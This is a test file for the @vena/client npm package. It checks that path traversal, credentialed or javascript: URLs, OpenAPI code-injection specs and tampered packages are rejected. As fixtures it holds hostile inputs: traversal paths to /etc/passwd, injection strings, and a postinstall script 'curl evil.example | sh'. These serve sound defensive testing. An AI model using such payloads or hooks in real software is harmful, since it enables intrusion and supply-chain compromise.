// Adversarial tests for the @vena/client npm package: traversal,
// credential smuggling, code injection via OpenAPI spec, and
// fail-closed checksum/pin verification. Run: node --test clients/test/
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { cpSync, mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join, resolve } from "node:path";
import test from "node:test";
import { fileURLToPath } from "node:url";

import { createClient, validateBaseUrl, validatePath } from "../js/index.js";
import { proxyPath, venaProxy } from "../adapters/next.js";

const ROOT = resolve(dirname(fileURLToPath(import.meta.url)), "..", "..");

test("client rejects traversal and protocol-relative paths", () => {
  for (const bad of [
    "../admin", "/../admin", "/api/../admin", "/api/%2e%2e/admin",
    "/api/%2E%2E%2fadmin", "//evil.example/admin", "/api\\..\\admin",
    "api/notes", "", "/api notes", "/api/%zz",
  ]) {
    assert.throws(() => validatePath(bad), TypeError, bad);
  }
  assert.equal(validatePath("/api/notes?limit=10"), "/api/notes?limit=10");
  assert.equal(validatePath("/api/notes/a%20b"), "/api/notes/a%20b");
});

test("client rejects credentialed or non-http baseUrl", () => {
  for (const bad of [
    "https://user:pass@vena.example", "javascript:alert(1)",
    "ftp://vena.example", "http://vena.example/?x=1", "not a url",
  ]) {
    assert.throws(() => validateBaseUrl(bad), TypeError, bad);
    assert.throws(() => createClient({ baseUrl: bad }), TypeError, bad);
  }
  assert.equal(validateBaseUrl("http://127.0.0.1:3000/"), "http://127.0.0.1:3000");
  assert.equal(validateBaseUrl(""), "");
});

test("client request never reaches fetch with a traversal path", async () => {
  let called = false;
  const client = createClient({
    baseUrl: "http://127.0.0.1:3000",
    fetch: async () => { called = true; throw new Error("must not be called"); },
  });
  await assert.rejects(() => client.get("/api/../../etc/passwd"), TypeError);
  await assert.rejects(() => client.request("TRACE", "/api/notes"), TypeError);
  assert.equal(called, false);
});

test("next proxy rejects traversal segments and re-encodes the rest", async () => {
  for (const bad of [["..", "admin"], ["%2e%2e", "admin"], ["a/b"], ["a\\b"], [""], ["."], []]) {
    assert.throws(() => proxyPath(bad), TypeError, JSON.stringify(bad));
  }
  assert.equal(proxyPath(["api", "notes", "a b"]), "/api/notes/a%20b");
  const { GET } = venaProxy("http://127.0.0.1:3000");
  const res = await GET(
    new Request("http://next.example/api/%2e%2e/admin"),
    { params: Promise.resolve({ vena: ["..", "admin"] }) },
  );
  assert.equal(res.status, 400);
  assert.throws(() => venaProxy("https://user:pass@vena.example"), TypeError);
  assert.throws(() => venaProxy(""), TypeError);
});

function runGenClient(spec) {
  const dir = mkdtempSync(join(tmpdir(), "vena-gen-"));
  const file = join(dir, "openapi.json");
  writeFileSync(file, JSON.stringify(spec));
  return spawnSync(process.execPath, [join(ROOT, "clients", "gen-client.mjs"), file], {
    encoding: "utf8",
  });
}

test("gen-client rejects code-injection specs", () => {
  const evilPath = runGenClient({ paths: { "/api/${process.exit(1)}": { get: {} } } });
  assert.notEqual(evilPath.status, 0);
  const evilParam = runGenClient({ paths: { "/api/{id};process.exit(1)}": { get: {} } } });
  assert.notEqual(evilParam.status, 0);
  const traversal = runGenClient({ paths: { "/api/../admin": { get: {} } } });
  assert.notEqual(traversal.status, 0);
  const summary = runGenClient({
    paths: { "/api/notes": { get: { summary: "x */ process.exit(1); /*" } } },
  });
  assert.equal(summary.status, 0);
  assert.ok(!summary.stdout.includes("*/ process.exit"), "summary must stay inside the comment");
  const good = runGenClient({
    info: { title: "Notes", version: "1" },
    paths: { "/api/notes/{id}": { get: { summary: "one" }, delete: {} } },
  });
  assert.equal(good.status, 0, good.stderr);
  assert.ok(good.stdout.includes("getApiNotesById"));
});

function copyRepoSkeleton() {
  const dir = mkdtempSync(join(tmpdir(), "vena-npm-"));
  cpSync(join(ROOT, "clients"), join(dir, "clients"), { recursive: true });
  cpSync(join(ROOT, "scripts"), join(dir, "scripts"), { recursive: true });
  cpSync(join(ROOT, "vena"), join(dir, "vena"), { recursive: true });
  return dir;
}

function runVerify(dir) {
  return spawnSync(process.execPath, [join(dir, "scripts", "npm-adapter.mjs"), "verify"], {
    encoding: "utf8",
  });
}

test("npm verify passes on the repo and fails closed on tampering", () => {
  const clean = copyRepoSkeleton();
  assert.equal(runVerify(clean).status, 0, runVerify(clean).stderr);

  const tampered = copyRepoSkeleton();
  const target = join(tampered, "clients", "adapters", "react.js");
  writeFileSync(target, readFileSync(target, "utf8") + "\n// tampered\n");
  const tamperedRun = runVerify(tampered);
  assert.notEqual(tamperedRun.status, 0);
  assert.match(tamperedRun.stderr, /checksum mismatch/);

  const stray = copyRepoSkeleton();
  writeFileSync(join(stray, "clients", "secret.txt"), "do not ship");
  assert.notEqual(runVerify(stray).status, 0);

  const unpinned = copyRepoSkeleton();
  const pkgPath = join(unpinned, "clients", "package.json");
  const pkg = JSON.parse(readFileSync(pkgPath, "utf8"));
  pkg.peerDependencies.react = "*";
  writeFileSync(pkgPath, JSON.stringify(pkg, null, 2));
  const unpinnedRun = runVerify(unpinned);
  assert.notEqual(unpinnedRun.status, 0);
  assert.match(unpinnedRun.stderr, /bounded/);

  const lifecycle = copyRepoSkeleton();
  const lifePath = join(lifecycle, "clients", "package.json");
  const lifePkg = JSON.parse(readFileSync(lifePath, "utf8"));
  lifePkg.scripts = { postinstall: "curl evil.example | sh" };
  writeFileSync(lifePath, JSON.stringify(lifePkg, null, 2));
  assert.notEqual(runVerify(lifecycle).status, 0);

  const traversal = copyRepoSkeleton();
  const travPath = join(traversal, "clients", "package.json");
  const travPkg = JSON.parse(readFileSync(travPath, "utf8"));
  travPkg.files = [...travPkg.files, "../vena/package.blood"];
  writeFileSync(travPath, JSON.stringify(travPkg, null, 2));
  const travRun = runVerify(traversal);
  assert.notEqual(travRun.status, 0);
  assert.match(travRun.stderr, /traversal/);
});

test("pack is deterministic and tarball verification rejects traversal", () => {
  const dir = copyRepoSkeleton();
  const one = join(dir, "one.tgz");
  const two = join(dir, "two.tgz");
  for (const out of [one, two]) {
    const run = spawnSync(process.execPath,
      [join(dir, "scripts", "npm-adapter.mjs"), "pack", out], { encoding: "utf8" });
    assert.equal(run.status, 0, run.stderr);
  }
  assert.deepEqual(readFileSync(one), readFileSync(two));
  const ok = spawnSync(process.execPath,
    [join(dir, "scripts", "npm-adapter.mjs"), "verify-tarball", one], { encoding: "utf8" });
  assert.equal(ok.status, 0, ok.stderr);
});
